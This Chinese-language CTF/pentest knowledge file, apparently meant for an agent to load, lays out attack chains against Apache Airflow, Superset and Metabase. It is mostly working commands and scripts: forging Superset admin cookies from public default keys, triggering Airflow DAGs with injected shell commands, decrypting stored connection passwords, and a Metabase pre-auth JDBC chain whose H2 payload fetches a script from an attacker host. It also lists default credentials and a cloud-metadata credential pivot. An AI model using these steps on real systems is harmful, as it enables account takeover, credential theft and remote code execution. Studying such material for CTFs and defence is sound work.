---
title: Airflow、Superset 与 Metabase 数据编排与 BI 平台的认证伪造与 RCE
categories: ["web"]
topics: ["airflow", "superset", "metabase", "secret-key-forgery", "sql-lab"]
signals: ["/api/v1/dags", "flask-unsign", "setup-token", "/superset/sql_json", "airflow.cfg fernet_key"]
load_when: 遇到 Apache Airflow、Apache Superset、Metabase 等数据编排或 BI 平台，需要从默认密钥伪造会话走到命令执行时载入
---

> **适用版本**：Airflow 1.10–2.9.2、Superset ≤2.0.1（CVE-2023-27524）、Metabase <0.46.6.1 / <1.46.6.1
> **最后更新**：2026-12-06
> **覆盖**：Airflow 未授权 Web/API 与 DAG 注入、`fernet_key` 连接串解密；Superset 默认 `SECRET_KEY` 会话伪造与 SQL Lab 任意 SQL；Metabase `setup-token` → JDBC RCE
> **参考**：见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：8080 出现 Airflow 的 `DAGs` / `Browse` 侧边栏与 `/home` 图表；8088 出现 Superset 的 `Welcome` 与 `Dashboards`；3000 出现 Metabase 的蓝白登录卡与 `/api/health` 的 `{"status":"ok"}`。这三个平台都有「无认证或默认密钥即可拿管理员」的历史，优先级高于找 RCE  gadget。

```bash
# 1) Airflow 指纹与版本
curl -s http://TARGET:8080/health
curl -s http://TARGET:8080/version
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET:8080/admin/
curl -s http://TARGET:8080/api/v1/dags | jq '.dags[]?.dag_id'
# 2) Airflow 未授权时直接看 DAG 源码与连接
curl -s http://TARGET:8080/api/v1/connections | jq '.connections[]? | {conn_id,conn_type,host,login}'
curl -s 'http://TARGET:8080/dags?search=flag' | grep -o 'echo[^<]*'
# 3) Superset 指纹与配置泄露
curl -s -i http://TARGET:8088/login/ | grep -i 'set-cookie\|superset'
curl -s http://TARGET:8088/api/v1/me | jq .
curl -s http://TARGET:8088/health
# 4) Superset: 用默认 SECRET_KEY 解现有 cookie
flask-unsign --decode --cookie '<session cookie>' 2>/dev/null
# 5) Metabase: 拿 setup-token（最关键的未授权信息泄露点）
curl -s http://TARGET:3000/api/session/properties | jq -r '."setup-token"'
curl -s http://TARGET:3000/api/health
# 6) Metabase: 确认版本与 setup 端点是否仍开放
curl -s -o /dev/null -w '%{http_code}\n' -X POST http://TARGET:3000/api/setup/validate
```

| 现象 | 推断 |
| --- | --- |
| `/api/v1/dags` 无 cookie 返回 200 且列出 dag_id | Airflow Web 未启用认证，可直接读 DAG 源码与触发 |
| `/admin/` 302 到 `/login/?next=/admin/` 且 `/api/v1/me` 401 | 有 RBAC 认证，转「找 `fernet_key` / 弱口令 / 泄露的 session」 |
| `GET /api/v1/dags` 里 `file_token` 有值且 `is_paused=false` | DAG 已解析，`POST dagRuns` 带 `conf` 即触发命令行执行 |
| Superset `/login/` 200 且响应含 `session=<长串>` | 拿到 Flask 签名 cookie，可直接离线爆破/伪造 |
| `flask-unsign --decode` 输出 `{'_user_id': 1}` | SECRET_KEY 已知或默认，伪造 admin 会话成功在望 |
| Metabase `/api/session/properties` 返回非空 `setup-token` | CVE-2023-38646 前置条件成立 |
| Metabase `/api/setup/validate` 返回 403/400 | 已打补丁或已初始化完成，转 `/api/dataset` 需认证路径 |
| Airflow `/version` 返回 `2.9.3` 及以下且能新增 DAG 文件 | 同时命中 CVE-2024-39877 与「写 DAG 目录」两条路 |

## 核心知识点

### Airflow 的授权模型：`authenticate` 一个开关

Airflow 1.10 的 `airflow.cfg` 默认 `[webserver] authenticate = False`，整个 Web UI 与 `/admin/` 对外开放；2.x 起默认改为 True 并要求 `auth_backend`，但大量 CTF 镜像、Helm 老 chart 与「内网不需要认证」的部署仍然关着。关闭认证时可直接访问 Flask-AppBuilder 的 `/admin/airflow/connection/`（连接管理）、`/admin/airflow/variable/`（变量管理）与 `/api/v1/dags`。

Airflow 的执行模型决定了三条独立的提权路径，选中哪条取决于你能改什么：

1. **能写 `dags_folder`**（`/api/v1/variables` 不行，必须文件写）：丢一个 `.py` 进去，scheduler 的 DAG 解析器会 `exec` 它并调用 `DAG()` 构造——解析期就能执行顶层代码，这条最直接。
2. **能改 DAG 参数**：触发时带 `conf`，DAG 里 `BashOperator(bash_command="{{ dag_run.conf['cmd'] }}")` 会把它 Jinja 渲染进 shell；`PythonOperator` 同理，把 `op_args`/`op_kwargs` 绑到 `eval`/`exec` 上。
3. **能直连消息队列**：CeleryExecutor 下 broker（Redis/RabbitMQ）无认证，见 CVE-2020-11981。

```text
GET  /api/v1/dags                                  # 列出 dag_id、is_paused、file_token
POST /api/v1/dags/<dag_id>/dagRuns                 # body {"conf":{"cmd":"id"},"logical_date":null}
GET  /api/v1/dags/<dag_id>/dagRuns/<run_id>/tasks  # 看 task 状态与日志
```

### CVE-2024-39877：`doc_md` 在 scheduler 里被渲染

影响 Airflow 2.4.0 ≤ v < 2.9.3，CWE-94。已认证的 DAG 作者可以在 DAG 定义里塞入恶意 `doc_md`，scheduler 渲染文档时在**调度器进程**上下文执行代码——也就是说拿到了 scheduler 权限，而 scheduler 持有 metadata DB 凭据与所有连接串。修复是上游 PR #40522「Disable rendering for doc_md」，随 2.9.3 发布（PR 于 2024-07-02 合并）。这条对「只有 DAG 编辑权、没有文件写权」的场景是正解。

### `fernet_key`：把数据库里的连接串解回明文

Airflow 的 Connection 密码可以加密存储，密钥就是 `airflow.cfg` 里的 `[core] fernet_key`（base64 的 32 字节 Fernet key）。拿到配置后离线解密，不需要任何 RCE：

```text
ciphertext = <Connection.password 或 extra 字段>   # 形如 gAAAAAB...
f = Fernet(fernet_key.encode())
plain = f.decrypt(ciphertext.encode()).decode()
```

`sql_alchemy_conn` 里的 metadata DB 凭据本身常是明文，直接连库读 `connection` 表即可拿全部连接口令（`password` 字段是加密的，`extra` 里可能有 key）。

### CVE-2023-27524：Superset 默认 SECRET_KEY 伪造 admin 会话

影响 Superset ≤2.0.1，2.1.0 修复；CVSS 8.9，CWE-1188（默认密钥），EPSS 约 98%，在 CISA KEV 里。Superset 用 Flask 的 `itsdangerous` 签名 `session` cookie，SECRET_KEY 在 `superset_config.py` 里，但发行版/镜像/文档示例长期留着一批「公开的默认值」：

| 候选 SECRET_KEY | 出处 |
| --- | --- |
| `\x02\x01thisismyscretkey\x01\x02\e\y\y\h` | <1.4.1 的硬编码默认值 |
| `CHANGE_ME_TO_A_COMPLEX_RANDOM_SECRET` | ≥1.4.1 的默认占位符 |
| `thisISaSECRET_1234` | 官方部署模板 |
| `YOUR_OWN_RANDOM_GENERATED_SECRET_KEY` | 文档示例 |
| `TEST_NON_DEV_SECRET` | docker compose 示例 |

拿到 cookie 后先 `flask-unsign --decode` 看结构，再逐个候选 `--unsign`，命中后 `--sign --cookie "{'_user_id': 1}" --secret '<key>' --legacy` 伪造管理员。判读顺序只有一条：**先把 SECRET_KEY/setup-token 这类「认证面」的东西拿到，再谈 SQL 与 RCE**；反过来先找 SQL 注入往往白费时间。

### Superset 的 SQL 面：SQL Lab 就是任意 SQL

登录后 SQL Lab 前端调 `POST /superset/sql_json/`（4.x 亦为 `/api/v1/sqllab/execute/`），body 形如 `{"database_id":1,"schema":"public","sql":"select 1","json":true,"runAsync":false}`。这里的 `database_id` 指向 `/api/v1/database` 里注册的数据源，而 `POST /api/v1/database` 允许管理员提交 `sqlalchemy_uri`——即任意 DB 连接串，与 `knowledge/springboot-jdbc-url-injection.md` 里的 JDBC `INIT`/`allowLoadLocalInfile` 思路同源。

两个配置开关决定能否走到 RCE：

- `SQLLAB_CTAS`/`ENABLE_SQLLAB_CTAS` 允许 CTAS，即 `CREATE TABLE ... AS SELECT`，可把查询结果落到攻击者指定的 schema；
- `ENABLE_TEMPLATE_PROCESSING` 打开后 SQL 里的 `{{ ... }}` 走 Jinja，可读服务端文件、调 Python 对象，直接 RCE。

### Metabase 的 `/api/dataset` 与 CVE-2023-38646

`/api/dataset` 是 Metabase 的原生查询入口：`POST {"database":1,"type":"native","native":{"query":"select 1"},"parameters":[]}`，需要有效 session，是「拿到会话之后的任意 SQL」。

CVE-2023-38646 影响开源版 <0.46.6.1、企业版 <1.46.6.1，是**预认证** RCE：

```text
GET  /api/session/properties      -> 取 "setup-token"（安装完成后仍然存在且未授权可读）
POST /api/setup/validate          -> body {"token":"<setup-token>","details":{"db":"...","details":{...}}}
                                    其中 details 里塞 JDBC 连接串 -> 驱动层攻击面
```

经典 H2 写法是 `jdbc:h2:mem:test;INIT=RUNSCRIPT FROM 'http://attacker/poc.sql'`，`poc.sql` 里 `CREATE ALIAS EXEC AS '...Runtime.getRuntime().exec(...)';CALL EXEC('cmd')`。但要注意 Metabase 对 H2 的 `INIT` 段做过剥离，公开绕过是改用其他引擎（Calif 团队用的 Postgres 路径，另有 CVE-2023-37470）。实战先确认版本与 `/api/setup` 是否可达，再决定用哪条驱动。

## 攻击链与解题流程

### Step 1 指纹与版本定位

**目的**：确定平台与版本，直接圈定可用 CVE 集合，避免拿 Metabase 的链去打 Airflow。

**命令**

```bash
curl -s http://TARGET:8080/version; curl -s http://TARGET:8080/health
curl -s http://TARGET:3000/api/health; curl -s http://TARGET:8088/health
curl -s -I http://TARGET:8080/ | grep -i 'server\|set-cookie'
```

**失败分支**：`/version` 与 `/health` 都 404 但首页像 Airflow，说明前面有反代重写了路径前缀，按 `Location` 头与静态资源 `/static/dist/` 的实际前缀换算所有端点。

### Step 2 先验「认证面」是否已破

**目的**：按「默认密钥/未授权 > 找注入」的顺序，先用最低成本拿管理员。

**命令**

```bash
# Airflow: 完全无认证？
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET:8080/api/v1/dags
# Superset: 用默认 SECRET_KEY 伪造 admin
flask-unsign --sign --cookie "{'_user_id': 1}" --secret 'CHANGE_ME_TO_A_COMPLEX_RANDOM_SECRET' --legacy
# Metabase: setup-token 是否泄露
curl -s http://TARGET:3000/api/session/properties | jq -r '."setup-token"'
```

**失败分支**：Airflow 返回 401、Superset 所有候选 key 都不匹配、Metabase `setup-token` 为 null——说明认证面完整，转 Step 5 从数据面找；不要在这里反复试密码（会锁号）。

### Step 3 Airflow 触发 DAG 拿命令执行

**目的**：把「能读 DAG」升级成「能执行」，优先用带 `conf` 渲染的 BashOperator。

**命令**

```bash
curl -s http://TARGET:8080/api/v1/dags | jq -r '.dags[] | "\(.dag_id)\t\(.is_paused)"'
curl -s -X POST http://TARGET:8080/api/v1/dags/flag_dag/dagRuns \
  -H 'Content-Type: application/json' \
  -d '{"conf":{"cmd":"cat /flag* > /tmp/o.txt; id > /tmp/i.txt"},"logical_date":null}'
curl -s "http://TARGET:8080/api/v1/dags/flag_dag/dagRuns/$(date -u +%Y-%m-%dT%H:%M:%S)/tasks" | jq '.tasks[].task_id'
```

**失败分支**：403 说明 API 需要认证但 UI 仍可点——用浏览器会话的 `session` cookie 重放；返回 `{"detail":"DAG not found"}` 时注意 `dag_id` 大小写与 `_`，可从 `/dags` 页面 HTML 里 grep。

### Step 4 解密连接串 / 写 DAG 文件

**目的**：当 DAG 的 `conf` 没有被渲染进命令时，改走「读配置 + 解密」或「直接落 DAG 文件」。

**命令**

```bash
python3 airflow_fernet.py '<fernet_key>' 'gAAAAAB...'
# 若能从 Web 或路径穿越读到 airflow.cfg，先看这几行
grep -E '^(fernet_key|sql_alchemy_conn|authenticate|dags_folder)' airflow.cfg
```

**失败分支**：`cryptography.fernet.InvalidToken` 说明 key 不对或该字段未加密（明文直接可用）；`fernet_key` 为空时 Airflow 会拒绝加密连接，此时连接密码本来就是明文。

### Step 5 Superset 从会话到任意 SQL

**目的**：用伪造的 admin 会话进 SQL Lab，读业务库里的 flag 或密钥。

**命令**

```bash
curl -s http://TARGET:8088/api/v1/database/ | jq '.result[] | {id,database_name,backend}'
curl -s -X POST http://TARGET:8088/api/v1/sqllab/execute/ \
  -H 'Cookie: session=<伪造的 cookie>' -H 'Content-Type: application/json' \
  -d '{"database_id":1,"schema":"public","sql":"select * from flags","json":true,"runAsync":false}'
```

**失败分支**：`{"message":"CSRF token is missing"}` 时先 `GET /api/v1/security/csrf_token/` 拿 token 并带 `X-CSRFToken`；`database_id` 不存在则从 `/api/v1/database/` 的实际列表里挑。

### Step 6 Metabase setup-token → 驱动层 RCE

**目的**：在完全没有凭据时，用 `setup-token` 走 `/api/setup/validate` 完成预认证 RCE。

**命令**

```bash
python3 metabase_38646.py http://TARGET:3000 'id > /tmp/mb'
```

**失败分支**：返回 `{"errors":{"token":"..."}}` 说明 token 已被消费，重读 `/api/session/properties`；返回驱动未找到（`No suitable driver`）时换引擎或换 JDBC 参数，把 `poc.sql` 挂在自己的 HTTP 服务上并确认目标能出网。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| Airflow 1.10 全开 | `authenticate = False` | `/admin/airflow/connection/` 可直接看连接；`/admin/airflow/variable/` 可读变量 |
| Airflow 2.x RBAC + 默认 `admin` 口令 | 初始化脚本用了 `admin/admin` | `/login/` 是 Flask-AppBuilder，先试 `admin:admin`、`airflow:airflow` |
| `AUTH_ROLE_PUBLIC = Admin` | 误配 `webserver_config.py` | 匿名访问即是 Admin，`/api/v1/*` 全通，无需任何伪造 |
| DAG 目录可写 | `dags_folder` 在可写卷上 | 放 `pwn.py` 内含顶层 `os.system`，等 scheduler 解析（默认 30s 一轮） |
| DAG 只有 UI 编辑权 | 2.4.0 ≤ v < 2.9.3 | CVE-2024-39877 的 `doc_md` 在 scheduler 渲染，等于 scheduler 权限 |
| Celery broker 暴露 | Redis 6379 / RabbitMQ 5672 无认证 | CVE-2020-11981：直接向队列投递 task，worker 侧执行 |
| Superset 版本 ≥2.1.0 | 默认 key 已轮换 | 改找 `superset_config.py` 泄露（`/static/`、备份文件、`/superset/explore/` 报错栈） |
| Superset 开了模板处理 | `ENABLE_TEMPLATE_PROCESSING = True` | SQL 里 `{{ ''.__class__.__mro__ }}` 直接走 Jinja，读写文件到 RCE |
| Metabase 已打补丁 | `/api/setup/validate` 403 | 转需认证的 `/api/dataset`；先找默认 `admin@example.com` 或泄露的 session |
| Metabase H2 INIT 被剥离 | 版本 ≥0.46.6.1 前但驱动做了过滤 | 换 Postgres/MySQL 驱动的连接参数（CVE-2023-37470 路径） |

## 工具与脚本模板

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| `flask-unsign` | ≥1.0（Paradoxis） | 爆破/解码/重签 Flask session | 老版本 itsdangerous 需 `--legacy` |
| `cryptography` | ≥3.4 | Fernet 解密 Airflow 连接密码 | `Fernet(key).decrypt()` |
| `requests` | ≥2.28 | 打三个平台的 REST API | Airflow 用 `Authorization: Basic`，Superset 用 cookie |
| `jq` | ≥1.6 | 解析 `/api/v1/dags`、`/api/session/properties` | Metabase 的键名带连字符，需 `."setup-token"` |
| `curl` | ≥7.86 | 一次性探活 | Superset 的 CSRF 需要先 GET 再 POST |

```python
#!/usr/bin/env python3
# airflow_fernet.py —— 用 airflow.cfg 里的 fernet_key 解密 Connection 密码/extra
# 用法: python3 airflow_fernet.py '<fernet_key>' 'gAAAAAB...'
import sys
from cryptography.fernet import Fernet, InvalidToken

key, token = sys.argv[1].strip(), sys.argv[2].strip()
try:
    print(Fernet(key.encode()).decrypt(token.encode()).decode())
except InvalidToken:
    sys.exit("[-] InvalidToken: key 不对，或该字段是明文/用了别的 key")
```

```bash
#!/usr/bin/env bash
# superset_forge.sh —— 用一批公开默认 SECRET_KEY 伪造 Superset admin 会话
# 用法: ./superset_forge.sh 'http://target:8088' '<原 session cookie>'
BASE=$1; COOKIE=$2
KEYS=(
  $'\x02\x01thisismyscretkey\x01\x02\\e\\y\\y\\h'
  'CHANGE_ME_TO_A_COMPLEX_RANDOM_SECRET'
  'thisISaSECRET_1234'
  'YOUR_OWN_RANDOM_GENERATED_SECRET_KEY'
  'TEST_NON_DEV_SECRET'
)
echo "[*] 原始 cookie 解析:"
flask-unsign --decode --cookie "$COOKIE" 2>/dev/null
for k in "${KEYS[@]}"; do
  if flask-unsign --unsign --cookie "$COOKIE" --secret "$k" >/dev/null 2>&1; then
    echo "[+] 命中 SECRET_KEY: $k"
    NEW=$(flask-unsign --sign --cookie "{'_user_id': 1}" --secret "$k" --legacy)
    echo "[*] 伪造 admin cookie: $NEW"
    curl -s "$BASE/api/v1/me" -H "Cookie: session=$NEW" | head -c 400; echo
    exit 0
  fi
done
echo "[-] 全部候选未命中，转找 superset_config.py 泄露"
```

```python
#!/usr/bin/env python3
# metabase_38646.py —— CVE-2023-38646 预认证探测（只验证 token 可用性，不落 payload）
# 用法: python3 metabase_38646.py http://target:3000
import json, sys, requests

BASE = sys.argv[1].rstrip("/")
s = requests.Session()
props = s.get(f"{BASE}/api/session/properties", timeout=10)
token = (props.json() or {}).get("setup-token")
if not token:
    sys.exit("[-] 无 setup-token：已初始化或已修复，转 /api/dataset 认证路径")
print(f"[+] setup-token = {token}")
body = {"token": token, "details": {"is_on_demand": False, "is_full_sync": False,
        "engine": "h2", "details": {"db": "zip:/app/metabase.jar!/sample-dataset.db;COMPRESS=TRUE"}}}
r = s.post(f"{BASE}/api/setup/validate", json=body, timeout=15)
print("[*] validate ->", r.status_code, r.text[:400])
print("[i] 200 且无 errors 说明 token 有效，可换 engine=postgres 的 details 进驱动攻击面")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 拿 Superset 的 cookie 直接当合法会话 | `/api/v1/me` 返回 401 或登录页 HTML | 先 `flask-unsign --decode` 确认里层是 `{'_user_id': N}`，再 `--unsign` 找 key |
| `--legacy` 漏加 | `flask-unsign --sign` 成功但服务端不认 | 老 itsdangerous 的签名格式不同，两个都试；或改用 `--cookie` 原样重放 |
| 把 `_user_id=1` 当唯一 id | 伪造后仍是普通用户视图 | 遍历 `_user_id` 1..10，admin 常在 1，但自建库可能不是 |
| Airflow API 用错认证方式 | 带 cookie 仍 401 | 2.x 的 `/api/v1/*` 用 `Authorization: Basic base64(user:pass)` 或 JWT；UI 的 session cookie 不一定通用 |
| `logical_date` 传当前时间报 400 | `{"detail":"logical_date is in the future"}` | 传 `null` 让服务端取当前，或传已过去的时刻；部分版本字段名是 `execution_date` |
| DAG 触发成功但没执行 | `dagRuns` 返回 200，`tasks` 为空 | DAG 可能 `is_paused=true`，先 `PATCH /api/v1/dags/<id>` 设 `{"is_paused":false}` |
| Metabase `setup-token` 读取路径写错 | `jq -r ."setup-token"` 输出 null | 键名带连字符，必须 `."setup-token"`；有些版本在 `.setup-token` 嵌在 `settings` 里 |
| Fernet 解密报 padding 错 | `InvalidToken` 或 `Invalid padding bytes` | key 必须是 32 字节 base64（44 字符含 `=`）；`fernet_key` 可能配了多把逗号分隔 |
| 把 Metabase `INIT` 当万能 | 报 `Syntax error in SQL statement` | 高版本会剥离 H2 `INIT`，先打诊断确认驱动版本，再换引擎 |

## 进阶方向

- Airflow 的 `secrets backend`（Vault/AWS SM）配置泄露后，`/api/v1/variables` 与连接可越过 DB 直接取。
- Superset 的 `dbs` 表与 `Dashboard` 的 `json_metadata` 常缓存 SQL 与图表配置，包含内部库结构。
- Metabase 的 `/api/collection` 与 `/api/card` 在低权会话下可枚举全部问题定义，等价于拿到 SQL 资产清单。
- 三者共同的上层是「容器内云凭据」：Airflow worker 常挂 IAM role，拿命令后打 IMDS `169.254.169.254`。
- 与 `knowledge/web-springboot-jdbc-url-injection.md` 联动：Superset 的 `sqlalchemy_uri` 与 Metabase 的 JDBC 参数是同一类驱动层攻击面。
- Airflow 2.10+ 的 `fab` provider 与 OIDC 集成会改变默认认证，评估时先确认 `auth_manager`。

## 参考来源

- Apache Airflow 安全模型（Web 认证、DAG 作者权责）：<https://airflow.apache.org/docs/apache-airflow/stable/security/security_model.html>（访问于 2026-12-06）
- NVD：CVE-2024-39877（Airflow `doc_md` 在 scheduler 上下文执行代码，2.4.0 ≤ v < 2.9.3）：<https://nvd.nist.gov/vuln/detail/CVE-2024-39877>（访问于 2026-12-06）
- apache/airflow PR #40522「Disable rendering for doc_md」（2.9.3 修复提交，2024-07-02 合并）：<https://github.com/apache/airflow/pull/40522>（访问于 2026-12-06）
- NVD：CVE-2020-11981（Airflow CeleryExecutor broker 注入导致任意命令）：<https://nvd.nist.gov/vuln/detail/CVE-2020-11981>（访问于 2026-12-06）
- NVD：CVE-2023-27524（Superset 默认 SECRET_KEY 导致会话伪造，≤2.0.1）：<https://nvd.nist.gov/vuln/detail/CVE-2023-27524>（访问于 2026-12-06）
- CISA KEV 条目（CVE-2023-27524 在野利用状态）：<https://www.cisa.gov/known-exploited-vulnerabilities-catalog?field_cve=CVE-2023-27524>（访问于 2026-12-06）
- NVD：CVE-2023-38646（Metabase `setup-token` → JDBC 预认证 RCE，<0.46.6.1 / <1.46.6.1）：<https://nvd.nist.gov/vuln/detail/CVE-2023-38646>（访问于 2026-12-06）
- Flask-Unsign（Flask session 解码/爆破/重签工具）：<https://github.com/Paradoxis/Flask-Unsign>（访问于 2026-12-06）
